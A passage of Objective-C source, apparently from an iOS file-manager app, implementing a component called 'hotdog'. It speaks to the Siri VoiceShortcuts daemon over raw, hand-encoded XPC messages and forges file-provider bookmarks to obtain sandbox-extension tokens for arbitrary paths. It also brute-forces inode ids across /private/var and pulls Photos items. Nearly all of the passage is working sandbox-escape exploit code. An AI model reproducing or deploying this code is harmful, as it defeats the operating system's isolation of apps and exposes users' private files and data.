    if (value > ((uint64_t)1 << 40)) { *ok = NO; return 0; }
    return (NSUInteger)value;
}

static id wq_hd_p17_parse(const uint8_t *b, NSUInteger len, NSUInteger off, int depth,
                          NSUInteger *next, BOOL *ok)
{
    if (!*ok) return nil;
    if (depth > 32 || off >= len) { *ok = NO; return nil; }
    uint8_t token = b[off];
    uint8_t high = token & 0xF0;
    uint8_t low = token & 0x0F;
    NSUInteger pos = off + 1;
    if (token == 0xE0) { *next = pos; return [NSNull null]; }
    if (token == 0xB0) { *next = pos; return @YES; }
    if (token == 0xC0) { *next = pos; return @NO; }
    if (high == 0x10) {
        if (low == 0 || low > 8 || pos + low > len) { *ok = NO; return nil; }
        int64_t value = 0;
        for (NSUInteger i = 0; i < low; i++) value |= (int64_t)b[pos + i] << (8 * i);
        if (low < 8 && (b[pos + low - 1] & 0x80)) value |= -((int64_t)1 << (8 * low));
        *next = pos + low;
        return @(value);
    }
    if (high == 0x40) {
        NSUInteger size = wq_hd_p17_dyn_size(b, len, low, &pos, ok);
        if (!*ok || pos + size > len) { *ok = NO; return nil; }
        NSData *data = [NSData dataWithBytes:b + pos length:size];
        *next = pos + size;
        return data;
    }
    if (high == 0x60) {
        NSUInteger units = wq_hd_p17_dyn_size(b, len, low, &pos, ok);
        if (!*ok || units > (len - pos) / 2) { *ok = NO; return nil; }
        NSString *string = [[NSString alloc] initWithBytes:b + pos length:units * 2
                                                  encoding:NSUTF16LittleEndianStringEncoding];
        *next = pos + units * 2;
        return string ?: @"";
    }
    if (high == 0x70) {
        NSUInteger size = wq_hd_p17_dyn_size(b, len, low, &pos, ok);
        if (!*ok || pos + size > len) { *ok = NO; return nil; }
        NSUInteger chars = size;
        while (chars > 0 && b[pos + chars - 1] == 0) chars--;
        NSString *string = [[NSString alloc] initWithBytes:b + pos length:chars
                                                  encoding:NSUTF8StringEncoding];
        if (!string) string = [[NSString alloc] initWithBytes:b + pos length:chars
                                                     encoding:NSISOLatin1StringEncoding];
        *next = pos + size;
        return string ?: @"";
    }
    if (high == 0x80) {
        NSUInteger size = wq_hd_p17_dyn_size(b, len, low, &pos, ok);
        if (!*ok || size == 0 || size > 8 || pos + size > len) { *ok = NO; return nil; }
        uint64_t addr = 0;
        for (NSUInteger i = 0; i < size; i++) addr |= (uint64_t)b[pos + i] << (8 * i);
        if (addr >= len) { *ok = NO; return nil; }
        NSUInteger skip = 0;
        id value = wq_hd_p17_parse(b, len, (NSUInteger)addr, depth + 1, &skip, ok);
        *next = pos + size;
        return value;
    }
    if (high == 0xA0) {
        if (pos + 8 > len) { *ok = NO; return nil; }
        uint64_t end = 0;
        for (int i = 0; i < 8; i++) end |= (uint64_t)b[pos + i] << (8 * i);
        pos += 8;
        if (end >= len) { *ok = NO; return nil; }
        NSMutableArray *array = [NSMutableArray array];
        while (*ok && pos <= end) {
            if (array.count > 4096) { *ok = NO; return nil; }
            NSUInteger nextPos = pos;
            id value = wq_hd_p17_parse(b, len, pos, depth + 1, &nextPos, ok);
            if (!*ok) return nil;
            if (nextPos <= pos) { *ok = NO; return nil; }
            [array addObject:value ?: [NSNull null]];
            pos = nextPos;
        }
        if (!*ok) return nil;
        *next = pos;
        return array;
    }
    if (high == 0xD0) {
        if (pos + 8 > len) { *ok = NO; return nil; }
        uint64_t end = 0;
        for (int i = 0; i < 8; i++) end |= (uint64_t)b[pos + i] << (8 * i);
        pos += 8;
        if (end >= len) { *ok = NO; return nil; }
        NSMutableDictionary *dict = [NSMutableDictionary dictionary];
        while (*ok && pos <= end) {
            if (dict.count > 4096) { *ok = NO; return nil; }
            NSUInteger nextPos = pos;
            id key = wq_hd_p17_parse(b, len, pos, depth + 1, &nextPos, ok);
            if (!*ok || ![key isKindOfClass:NSString.class] || nextPos <= pos) { *ok = NO; return nil; }
            pos = nextPos;
            nextPos = pos;
            id value = wq_hd_p17_parse(b, len, pos, depth + 1, &nextPos, ok);
            if (!*ok || nextPos <= pos) { *ok = NO; return nil; }
            dict[key] = value ?: [NSNull null];
            pos = nextPos;
        }
        if (!*ok) return nil;
        *next = pos;
        return dict;
    }
    if (high == 0xF0) {
        if (low == 0 || low > 8 || pos + low > len) { *ok = NO; return nil; }
        uint64_t value = 0;
        for (NSUInteger i = 0; i < low; i++) value = (value << 8) | b[pos + i];
        *next = pos + low;
        return @(value);
    }
    *ok = NO;
    return nil;
}

static id wq_hd_p17_decode(NSData *data, BOOL *outOK)
{
    if (outOK) *outOK = NO;
    if (data.length < 8) return nil;
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    if (memcmp(bytes, "bplist17", 8) != 0) return nil;
    BOOL good = YES;
    NSUInteger next = 0;
    id value = wq_hd_p17_parse(bytes, data.length, 8, 0, &next, &good);
    if (!good) return nil;
    if (outOK) *outOK = YES;
    return value;
}

// Values in the daemon's reply are dictionaries describing Foundation
// objects ("$class", "NSCode", "NSDomain", "NS.data", ...), so the fields are
// read by key instead of being unarchived.
static NSData *wq_hd_encoded_data(id value)
{
    if ([value isKindOfClass:NSData.class]) return value;
    if ([value isKindOfClass:NSDictionary.class]) {
        for (NSString *key in @[@"NS.data", @"NS.bytes", @"data"]) {
            id inner = ((NSDictionary *)value)[key];
            if ([inner isKindOfClass:NSData.class]) return inner;
        }
    }
    return nil;
}

static NSString *wq_hd_encoded_url_path(id value)
{
    NSString *string = nil;
    if ([value isKindOfClass:NSString.class]) {
        string = value;
    } else if ([value isKindOfClass:NSDictionary.class]) {
        for (NSString *key in @[@"NS.relative", @"NSURL", @"NS.base"]) {
            id inner = ((NSDictionary *)value)[key];
            if ([inner isKindOfClass:NSString.class] && ![inner isEqualToString:@"$null"]) {
                string = inner;
                break;
            }
        }
    }
    if (!string.length) return nil;
    if ([string hasPrefix:@"file://"]) {
        // Same as the Python's _file_url_to_path: unquote the path by hand so
        // a trailing slash survives (NSURL.path drops it).
        NSString *rest = [string substringFromIndex:7];
        NSRange slash = [rest rangeOfString:@"/"];
        NSString *netloc = slash.location == NSNotFound ? rest : [rest substringToIndex:slash.location];
        NSString *path = slash.location == NSNotFound ? @"" : [rest substringFromIndex:slash.location];
        NSString *decoded = path.stringByRemovingPercentEncoding ?: path;
        if (netloc.length && ![netloc isEqualToString:@"localhost"])
            return [NSString stringWithFormat:@"//%@%@", netloc, decoded];
        return decoded;
    }
    return string;
}

static NSData *wq_hd_scope_from_wrapper(id wrapper)
{
    if (![wrapper isKindOfClass:NSDictionary.class]) return nil;
    for (NSString *key in @[@"NSURLScope", @"scope", @"NS.scope", @"_scope"]) {
        NSData *data = wq_hd_encoded_data(((NSDictionary *)wrapper)[key]);
        if (data.length) return data;
    }
    return nil;
}

static NSString *wq_hd_encoded_nserror(id error, NSInteger *outCode)
{
    if (!error || error == [NSNull null]) return nil;
    if ([error isKindOfClass:NSDictionary.class]) {
        NSDictionary *dict = error;
        id code = dict[@"NSCode"];
        id domain = dict[@"NSDomain"];
        if (code || domain) {
            NSInteger value = [code isKindOfClass:NSNumber.class] ? [code integerValue] : 0;
            if (outCode) *outCode = value;
            return [NSString stringWithFormat:@"%@ %ld",
                    [domain isKindOfClass:NSString.class] ? domain : @"(null)", (long)value];
        }
        NSArray *keys = [dict.allKeys sortedArrayUsingSelector:@selector(compare:)];
        return [NSString stringWithFormat:@"NSError(%@)", [keys componentsJoinedByString:@", "]];
    }
    if ([error isKindOfClass:NSString.class]) return error;
    return [error description];
}

static uint64_t gHDSequence;

static NSArray *wq_hd_raw_call(void *connection, NSString *selector, NSString *typesig, NSArray *args,
                               NSString *replysig, NSTimeInterval timeout,
                               NSString **outError, NSInteger *outCode)
{
    if (outCode) *outCode = 0;
    if (!connection || !wq_hd_xpc_load()) {
        if (outError) *outError = @"libxpc unavailable";
        if (outCode) *outCode = -1;
        return nil;
    }
    NSData *root = wq_hd_p17_encode_call(selector, typesig, args);
    void *message = gHDXpc.dict_create(NULL, NULL, 0);
    if (!message) {
        if (outError) *outError = @"could not build the XPC message";
        if (outCode) *outCode = -1;
        return nil;
    }
    static NSLock *sequenceLock;
    static dispatch_once_t sequenceOnce;
    dispatch_once(&sequenceOnce, ^{ sequenceLock = [NSLock new]; });
    [sequenceLock lock];
    uint64_t sequence = ++gHDSequence;
    [sequenceLock unlock];
    gHDXpc.dict_set_uint64(message, "f", 33);
    gHDXpc.dict_set_data(message, "root", root.bytes, root.length);
    gHDXpc.dict_set_uint64(message, "proxynum", 1);
    gHDXpc.dict_set_string(message, "replysig", replysig.UTF8String ?: "");
    gHDXpc.dict_set_uint64(message, "sequence", sequence);

    // The synchronous send runs on a worker thread so the caller can give up
    // after the timeout (and cancel the connection, as the Python does).
    __block void *reply = NULL;
    __block BOOL abandoned = NO;
    NSLock *box = [NSLock new];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        void *r = gHDXpc.send_sync(connection, message);
        [box lock];
        BOOL drop = abandoned;
        if (!drop) reply = r;
        [box unlock];
        if (drop) {
            if (r) gHDXpc.release(r);
            gHDXpc.release(message);
        } else {
            dispatch_semaphore_signal(sem);
        }
    });
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        void *late = NULL;
        [box lock];
        if (reply) {
            late = reply;
            reply = NULL;
        } else {
            abandoned = YES;
        }
        [box unlock];
        if (late) {
            gHDXpc.release(message);
            gHDXpc.release(late);
        }
        if (gHDXpc.cancel) gHDXpc.cancel(connection);
        if (outError) *outError = [NSString stringWithFormat:@"no reply within %.0f s", timeout];
        if (outCode) *outCode = -1001;
        return nil;
    }
    gHDXpc.release(message);
    if (!reply) {
        if (outError) *outError = @"nil XPC reply";
        if (outCode) *outCode = -1;
        return nil;
    }
    void *rootValue = gHDXpc.dict_get_value(reply, "root");
    if (!rootValue) {
        char *desc = gHDXpc.copy_description ? gHDXpc.copy_description(reply) : NULL;
        NSString *text = desc ? ([NSString stringWithUTF8String:desc] ?: @"(description)") : @"(no description)";
        if (desc) free(desc);
        gHDXpc.release(reply);
        NSString *lower = text.lowercaseString;
        NSInteger code = -1;
        NSString *message;
        if ([lower containsString:@"interrupt"] || [lower containsString:@"invalid"] ||
            [lower containsString:@"not running"] || [lower containsString:@"connection"]) {
            // Same shape NSXPC reports for a cut-off connection, which the
            // callers classify as the service not running (4097).
            code = 4097;
            message = [NSString stringWithFormat:@"%@ 4097 (%@)", NSCocoaErrorDomain, text];
        } else if ([lower containsString:@"permission"] || [lower containsString:@"denied"]) {
            code = EPERM;
            message = [NSString stringWithFormat:@"%@ %d (%@)", NSPOSIXErrorDomain, EPERM, text];
        } else {
            message = [@"xpc reply error: " stringByAppendingString:text];
        }
        if (outError) *outError = message;
        if (outCode) *outCode = code;
        return nil;
    }
    if (gHDXpc.get_type && gHDXpc.type_get_name) {
        const char *typeName = gHDXpc.type_get_name(gHDXpc.get_type(rootValue));
        if (typeName && strcmp(typeName, "data") != 0) {
            char *desc = gHDXpc.copy_description ? gHDXpc.copy_description(reply) : NULL;
            NSString *text = desc ? ([NSString stringWithUTF8String:desc] ?: @"(description)") : @"(no description)";
            if (desc) free(desc);
            gHDXpc.release(reply);
            if (outError) *outError = [NSString stringWithFormat:@"unexpected XPC reply root (%s): %@", typeName, text];
            if (outCode) *outCode = -1;
            return nil;
        }
    }
    const void *ptr = gHDXpc.data_get_ptr(rootValue);
    size_t length = gHDXpc.data_get_len(rootValue);
    if (!ptr || length == 0 || length > (16u << 20)) {
        gHDXpc.release(reply);
        if (outError) *outError = @"empty XPC reply root";
        if (outCode) *outCode = -1;
        return nil;
    }
    NSData *raw = [NSData dataWithBytes:ptr length:length];
    gHDXpc.release(reply);
    BOOL decoded = NO;
    id value = wq_hd_p17_decode(raw, &decoded);
    if (!decoded) {
        if (outError) *outError = @"could not decode the bplist17 reply";
        if (outCode) *outCode = -1;
        return nil;
    }
    if ([value isKindOfClass:NSArray.class]) {
        NSArray *array = value;
        // [reply, replySignature, [arguments...]]; getVoiceShortcuts returns
        // [reply, sig, [array, error]] the same way.
        if (array.count >= 3 && [array[2] isKindOfClass:NSArray.class]) return array[2];
        return array;
    }
    if (outError) *outError = @"unexpected reply shape";
    if (outCode) *outCode = -1;
    return nil;
}

static void *wq_hd_xpc_open(NSString **outError)
{
    if (!wq_hd_xpc_load()) {
        if (outError) *outError = @"libxpc unavailable";
        return NULL;
    }
    void *connection = gHDXpc.create_mach("com.apple.siri.VoiceShortcuts.xpc", NULL, 0);
    if (!connection) {
        if (outError) *outError = @"could not open com.apple.siri.VoiceShortcuts.xpc";
        return NULL;
    }
    gHDXpc.set_handler(connection, ^(void *event) { (void)event; });
    gHDXpc.resume(connection);
    wq_log(@"hotdog: raw XPC opened com.apple.siri.VoiceShortcuts.xpc");
    return connection;
}

// Sends resolveBookmarkData:completion: on the raw wire. *outTransport says
// whether the failure was at the transport level (timeout, XPC error) or a
// daemon reply (an NSError in the reply arguments, or a malformed reply).
static BOOL wq_hd_raw_resolve(void *connection, NSData *bm, NSString **outPath, NSData **outScope,
                              NSTimeInterval timeout, NSString **outError, NSInteger *outCode,
                              NSData **outPromiseScope, NSData **outOriginalScope, BOOL *outTransport)
{
    if (outPath) *outPath = nil;
    if (outScope) *outScope = nil;
    if (outPromiseScope) *outPromiseScope = nil;
    if (outOriginalScope) *outOriginalScope = nil;
    if (outTransport) *outTransport = NO;
    NSString *callError = nil;
    NSInteger callCode = 0;
    NSArray *arguments = wq_hd_raw_call(connection, @"resolveBookmarkData:completion:", @"v32@0:8@16@?24",
                                        @[bm ?: [NSData data], [NSNull null]],
                                        @"v32@?0@\"FPSandboxingURLWrapper\"8@\"NSData\"16@\"NSError\"24",
                                        timeout, &callError, &callCode);
    if (!arguments) {
        if (outTransport) *outTransport = YES;
        if (outError) *outError = callError ?: @"resolveBookmarkData failed";
        if (outCode) *outCode = callCode;
        return NO;
    }
    id wrapper = arguments.count > 0 ? arguments[0] : nil;
    id second = arguments.count > 1 ? arguments[1] : nil;
    id replyError = arguments.count > 2 ? arguments[2] : nil;
    NSData *scope = wq_hd_scope_from_wrapper(wrapper);
    NSString *path = nil;
    if ([wrapper isKindOfClass:NSDictionary.class]) {
        NSDictionary *dict = wrapper;
        path = wq_hd_encoded_url_path(dict[@"NSURL"]);
        if (outPromiseScope) *outPromiseScope = wq_hd_encoded_data(dict[@"promiseScope"]);
        if (outOriginalScope) *outOriginalScope = wq_hd_scope_from_wrapper(dict[@"originalDocumentURLWrapper"]);
    }
    if (!scope.length) scope = wq_hd_encoded_data(second);
    NSInteger errorCode = 0;
    NSString *errorText = wq_hd_encoded_nserror(replyError, &errorCode);
    if (replyError && replyError != [NSNull null]) {
        if (outError) *outError = errorText ?: @"resolveBookmarkData returned an error";
        if (outCode) *outCode = errorCode;
        return NO;
    }
    if (!scope.length) {
        if (outError) *outError = @"no scope token in reply";
        if (outCode) *outCode = -1;
        return NO;
    }
    if (outPath) *outPath = path;
    if (outScope) *outScope = scope;
    return YES;
}

static void *gConnection;

static void *wq_hd_take_connection(void)
{
    void *old = gConnection;
    gConnection = NULL;
    return old;
}

static void wq_hd_close_connection(void *connection)
{
    if (!connection) return;
    if (gHDXpc.cancel) gHDXpc.cancel(connection);
    if (gHDXpc.release) gHDXpc.release(connection);
}

static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outURL, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError);

// One probe connection: open a fresh raw XPC connection and prove the daemon
// answers a resolve of our own tmp bookmark before handing the connection out.
static BOOL wq_hd_probe_connection(NSData *selfBM, void **outConn,
                                   NSString **outError, NSInteger *outCode)
{
    NSString *error = nil;
    void *connection = wq_hd_xpc_open(&error);
    if (!connection) {
        if (outError) *outError = error;
        if (outCode) *outCode = -1;
        return NO;
    }
    NSString *probeError = nil;
    NSInteger code = 0;
    BOOL ok = wq_hd_raw_resolve(connection, wq_hd_outgoing_bookmark(selfBM, YES),
                                NULL, NULL, 3.0, &probeError, &code, NULL, NULL, NULL);
    if (!ok) {
        wq_hd_close_connection(connection);
        if (outCode) *outCode = code;
        if (code == -1001) {
            if (outError) *outError = @"VoiceShortcuts XPC timed out (3s)";
        } else if (outError) {
            *outError = probeError ?: @"VoiceShortcuts XPC failed";
        }
        return NO;
    }
    if (outConn) *outConn = connection;
    else wq_hd_close_connection(connection);
    return YES;
}

// Connect and prove the daemon answers. A failure is retried after a short
// delay (a cold siriactionsd) and once more with the local protocol (the real
// protocol can be absent on some releases). The result is remembered, so a
// broken signature does not make every grant wait five seconds.
static BOOL wq_hd_connect_attempt(NSString **outError);

static BOOL wq_hd_connect(NSString **outError)
{
    __block NSString *error = nil;
    BOOL ok = wq_hd_connect_single(^int {
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        int known = -1;
        if (gHDConnected && gConnection) {
            known = 1;
        } else if (gHDLastConnectFailure && CFAbsoluteTimeGetCurrent() - gHDLastConnectFailure < kWQHDConnectRetry) {
            known = 0;
            error = gHDLastConnectDetail;
        }
        [lock unlock];
        return known;
    }, ^BOOL {
        return wq_hd_connect_attempt(&error);
    });
    if (!ok && outError) *outError = error ?: @"VoiceShortcuts XPC unavailable";
    return ok;
}

// One attempt; only wq_hd_connect runs it, and never two at once.
static BOOL wq_hd_connect_attempt(NSString **outError)
{
    NSRecursiveLock *lock = wq_hd_lock();
    uint64_t generation = wq_hd_generation();
    wq_hd_load_frameworks();
    NSString *tmp = NSTemporaryDirectory() ?: NSHomeDirectory();
    NSData *selfBM = nil;
    if (!wq_hd_bookmark_for(tmp, &selfBM, NULL) || !selfBM.length) {
        wq_hd_set_status(@"connection failed: could not bookmark the app's own folder");
        if (outError) *outError = @"self bookmark failed";
        return NO;
    }
    int mach = wq_hd_mach_lookup_status();
    if (mach > 0) wq_log(@"hotdog: sandbox_check(mach-lookup com.apple.siri.VoiceShortcuts.xpc) = denied (%d)", mach);

    void *conn = NULL;
    NSString *error = nil;
    NSInteger code = 0;
    BOOL ok = wq_hd_probe_connection(selfBM, &conn, &error, &code);
    // A service that didn't answer within the wait won't in the next one
    // either: one wait instead of several for everyone queued behind this.
    if (!ok && code != -1001) {
        // A cold siriactionsd can interrupt the first connection (4097).
        usleep(code == 4097 ? 150000 : 300000);
        ok = wq_hd_probe_connection(selfBM, &conn, &error, &code);
    }

    if (!ok) {
        BOOL hasDev = wq_hd_bool_entitlement(CFSTR("get-task-allow"));
        BOOL hasProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil;
        // 4097: the connection was cut off. siriactionsd does that to an app
        // whose signature names no app iOS knows (wq_hd_identity_check;
        // reproduced on iPadOS 27.0.1 with a mismatched application-identifier),
        // and a stuck service does it too. Siri and get-task-allow play no part.
        NSString *identity = code == 4097 ? wq_hd_identity_check() : nil;
        NSString *hint = identity ? @"; the Siri Shortcuts service doesn't recognize this app's signature (see the line above)"
            : code == 4097 ? @"; the Siri Shortcuts service isn't answering (the signature names an installed app, so a restart is the next step)" : @"";
        NSString *detail = [NSString stringWithFormat:@"%@ [dev=%d proto=%d sb=%d%@]",
                            error ?: @"VoiceShortcuts XPC failed", hasDev ? 1 : 0,
                            hasProto ? 1 : 0, mach, hint];
        wq_log(@"hotdog: VoiceShortcuts XPC %@", detail);
        // EPERM on WQ Files' own folder (seen on iOS 15.8.8 after many grants)
        // or 4097, the connection cut off (iOS 16.5): either way the service
        // isn't working, and restarting the device restarts it.
        BOOL refused = ([error hasPrefix:@"NSPOSIXErrorDomain"] && code == EPERM) ||
                       ([error hasPrefix:@"NSCocoaErrorDomain"] && code == 4097);
        if (refused && !identity) wq_log(@"hotdog: the Siri Shortcuts service isn't working; restarting the device (or, jailbroken, killing siriactionsd) restarts it");
        wq_hd_set_status([@"connection failed: " stringByAppendingString:detail]);
        if (outError) *outError = detail;
        [lock lock];
        if (gHDConnectGeneration == generation) {
            gHDLastConnectFailure = CFAbsoluteTimeGetCurrent();
            gHDLastConnectDetail = detail;
            gHDConnected = NO;
            gHDServiceRefused = refused;
            gHDIdentityProblem = identity;
        }
        [lock unlock];
        return NO;
    }

    [lock lock];
    BOOL current = gHDConnectGeneration == generation;
    void *replaced = NULL;
    if (current) {
        if (gConnection != conn) replaced = gConnection;
        gConnection = conn;
        gHDServiceRefused = NO;
        gHDIdentityProblem = nil;
        gHDConnected = YES;
        gHDLastConnectFailure = 0;
        gHDLastConnectDetail = nil;
    }
    [lock unlock];
    if (!current) {
        // hotd0g was reset while this probe ran (the Access Route changed):
        // its connection belongs to the old state.
        wq_hd_close_connection(conn);
        wq_log(@"hotdog: reset during the connection attempt; its connection was closed");
        if (outError) *outError = @"hotd0g was reset during the connection attempt";
        return NO;
    }
    // A connection left from before (gHDConnected was already NO) is closed
    // instead of staying open beside the new one.
    wq_hd_close_connection(replaced);
    wq_log(@"hotdog: connected to VoiceShortcuts");
    // Once, for comparison with Logs where the service cuts WQ Files off.
    static dispatch_once_t identityLogged;
    dispatch_once(&identityLogged, ^{ (void)wq_hd_identity_check(); });
    return YES;
}

// One synchronous resolveBookmarkData: round trip. Returns the scope token
// (the sandbox extension) and the path the daemon resolved to, or nil.
static BOOL wq_hd_resolve_bookmark(NSData *bm, NSString **outPath, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError)
{
    if (outPath) *outPath = nil;
    if (outScope) *outScope = nil;
    if (!bm.length) {
        if (outError) *outError = @"empty bookmark";
        return NO;
    }
    if (!wq_hd_connect(outError)) return NO;
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    void *connection = gConnection;
    [lock unlock];
    if (!connection) {
        if (outError) *outError = @"no VoiceShortcuts connection";
        return NO;
    }
    NSData *scope = nil;
    NSString *path = nil;
    NSData *promiseScope = nil;
    NSData *originalScope = nil;
    NSString *callError = nil;
    NSInteger code = 0;
    BOOL transport = NO;
    BOOL ok = wq_hd_raw_resolve(connection, wq_hd_outgoing_bookmark(bm, NO), &path, &scope,
                                timeout, &callError, &code, &promiseScope, &originalScope, &transport);
    if (!ok && transport) {
        // The service is gone or not answering. Without this, every folder
        // waited out the full timeout for each of its three attempts while
        // the route still counted as working. Drop the connection and let
        // the connect retry delay make the following grants fail at once.
        BOOL timedOut = code == -1001;
        NSString *reason = timedOut ? [NSString stringWithFormat:@"no reply within %.0f s", timeout]
                                    : (callError ?: @"VoiceShortcuts XPC failed");
        wq_log(@"hotdog: resolveBookmarkData failed (%@); dropping the connection", reason);
        [lock lock];
        // Only the connection in use says something about the route. One
        // that a reset or a newer connection has replaced fails here because
        // it was closed: stamping that as a fresh failure made the new
        // connection count as lost, and every grant fail for the retry delay.
        BOOL current = gConnection == connection;
        if (current) {
            gConnection = NULL;
            gHDConnected = NO;
            gHDLastConnectFailure = CFAbsoluteTimeGetCurrent();
            gHDLastConnectDetail = [@"connection lost: " stringByAppendingString:reason];
            // 4097: the connection was cut off, i.e. the service isn't running.
            // A timeout alone doesn't say that; the next connection test decides.
            if (code == 4097) gHDServiceRefused = YES;
        }
        [lock unlock];
        wq_hd_close_connection(connection);
        if (current) wq_hd_set_status([@"connection lost: " stringByAppendingString:reason]);
        if (outError) *outError = timedOut ? @"resolveBookmarkData got no reply" : reason;
        return NO;
    }
    if (!ok) {
        // A daemon-level refusal (an NSError in the reply, or a reply without
        // a token): the connection itself is fine, keep it.
        if (outError) *outError = callError ?: @"no scope token in reply";
        return NO;
    }
    // The wrapper can carry two more extensions (a promised file, the original
    // document); consume them so the grant is complete.
    if (promiseScope.length) wq_hd_hold_extra(wq_hd_consume_scope(promiseScope), @"promised file");
    if (originalScope.length) wq_hd_hold_extra(wq_hd_consume_scope(originalScope), @"original document");
    if (!scope.length) {
        if (outError) *outError = @"no scope token in reply";
        return NO;
    }
    if (outPath) *outPath = path;
    if (outScope) *outScope = scope;
    return YES;
}

// Forge "fp:/<blob>/<provider>/<domain>/<item>", resolve it and consume the
// token. Returns the handle (>= 0) and the resolved path, or a negative code.
static int64_t wq_hd_resolve_item(NSString *provider, NSString *domain, NSString *item,
                                  NSString **outPath, BOOL *outReadWrite)
{
    if (outPath) *outPath = nil;
    if (outReadWrite) *outReadWrite = NO;
    NSData *carrier = nil;
    NSString *blob = nil;
    if (!wq_hd_carrier(&carrier, &blob)) return -4;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain ?: @"", item];
    NSData *forged = wq_bm_rebuild(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged) return -4;
    NSString *resolved = nil;
    NSData *scope = nil;
    if (!wq_hd_resolve_bookmark(forged, &resolved, &scope, 8.0, NULL)) return -4;
    BOOL readWrite = wq_hd_scope_read_write(scope);
    int64_t handle = wq_hd_consume_scope(scope);
    if (handle < 0) return -5;
    if (outPath) *outPath = resolved;
    if (outReadWrite) *outReadWrite = readWrite;
    return handle;
}

static NSMutableDictionary<NSString *, NSNumber *> *gHDKnownInodes;

// LocalStorage resolves fid=<inode>. The inode comes from lstat when the
// path's metadata is readable; otherwise walk down from the data-volume home,
// granting each directory so the next component can be listed.
static unsigned long long wq_hd_inode(NSString *path)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0 && st.st_ino) return st.st_ino;

    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    if (!gHDKnownInodes) gHDKnownInodes = [NSMutableDictionary new];
    NSNumber *known = gHDKnownInodes[path];
    [lock unlock];
    if (known.unsignedLongLongValue) return known.unsignedLongLongValue;

    unsigned long long curIno = 0;
    NSString *curPath = nil;
    // The boot-root search below probes up to 512 inode ids, each an XPC round
    // trip. If the Shortcuts daemon answers slowly, that can run for minutes
    // and the UI appears hung. Stop after a wall-clock budget: a slow daemon
    // then fails fast and the caller falls back (worse_query, or the picker).
    CFAbsoluteTime inodeDeadline = CFAbsoluteTimeGetCurrent() + 8.0;
    for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
        if (!wq_hd_under(path, boot)) continue;
        NSNumber *rootKnown = nil;
        [lock lock];
        rootKnown = gHDKnownInodes[boot];
        [lock unlock];
        if (rootKnown.unsignedLongLongValue) {
            curIno = rootKnown.unsignedLongLongValue;
            curPath = boot;
            break;
        }
        struct stat bootStat;
        if (lstat(boot.fileSystemRepresentation, &bootStat) == 0 && bootStat.st_ino) {
            curIno = bootStat.st_ino;
            curPath = boot;
            [lock lock];
            gHDKnownInodes[boot] = @(bootStat.st_ino);
            [lock unlock];
            break;
        }
        for (unsigned long long i = 1; i <= 512; i++) {
            if (CFAbsoluteTimeGetCurrent() > inodeDeadline) {
                wq_log(@"hotdog: inode search for %@ gave up after the time budget (daemon too slow)", boot);
                break;
            }
            NSString *resolved = nil;
            int64_t handle = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                                [NSString stringWithFormat:@"fid=%llu", i], &resolved, NULL);
            if (handle < 0) continue;
            BOOL match = [wq_hd_norm(resolved ?: @"") isEqualToString:boot];
            wq_hd_release(handle);
            if (match) {
                curIno = i;
                curPath = boot;
                [lock lock];
                gHDKnownInodes[boot] = @(i);
                [lock unlock];
                break;
            }
        }
        if (curPath) break;
    }
    if (!curPath) return 0;

    NSUInteger start = curPath.pathComponents.count;
    NSArray<NSString *> *comps = path.pathComponents;
    for (NSUInteger i = start; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];
        [lock lock];
        NSNumber *step = gHDKnownInodes[nextPath];
        [lock unlock];
        if (step.unsignedLongLongValue) {
            curIno = step.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }
        struct stat child;
        if (lstat(nextPath.fileSystemRepresentation, &child) == 0 && child.st_ino) {
            curIno = child.st_ino;
            curPath = nextPath;
            [lock lock];
            gHDKnownInodes[curPath] = @(curIno);
            [lock unlock];
            continue;
        }
        NSString *ignored = nil;
        int64_t parent = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                            [NSString stringWithFormat:@"fid=%llu", curIno], &ignored, NULL);
        if (parent < 0) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) { wq_hd_release(parent); return 0; }
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        wq_hd_release(parent);
        if (!next) return 0;
        curIno = next;
        curPath = nextPath;
        [lock lock];
        gHDKnownInodes[curPath] = @(curIno);
        [lock unlock];
    }
    return curIno;
}

static int64_t wq_hd_try_photos(NSString *canonical, NSString **outError, BOOL *outReadWrite)
{
    if (outReadWrite) *outReadWrite = NO;
    NSString *item = wq_hd_photos_item(canonical);
    if (!item) {
        if (outError) *outError = @"not a Pictures/Containers path";
        return -1;
    }
    BOOL readWrite = NO;
    int64_t handle = wq_hd_resolve_item(kPhotosProvider, @"", item, NULL, &readWrite);
    if (handle < 0) {
        if (outError) *outError = @"PhotosFileProvider refused";
        return handle;
    }
    if (!wq_hd_openable(canonical)) {
        if (outError) *outError = @"token didn't open the path";
        wq_hd_release(handle);
        return -5;
    }
    if (outReadWrite) *outReadWrite = readWrite;
    return handle;
}

static int64_t wq_hd_try_fid(NSString *canonical, NSString **outError, BOOL *outReadWrite)
{
    if (outReadWrite) *outReadWrite = NO;
    if (!wq_hotdog_supports(canonical)) {
        if (outError) *outError = @"unsupported path";
        return -1;
    }
    unsigned long long ino = wq_hd_inode(canonical);
    if (!ino) {
        if (outError) *outError = @"inode unknown";
        return -3;
    }
    BOOL readWrite = NO;
    int64_t handle = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                        [NSString stringWithFormat:@"fid=%llu", ino], NULL, &readWrite);
    if (handle < 0) {
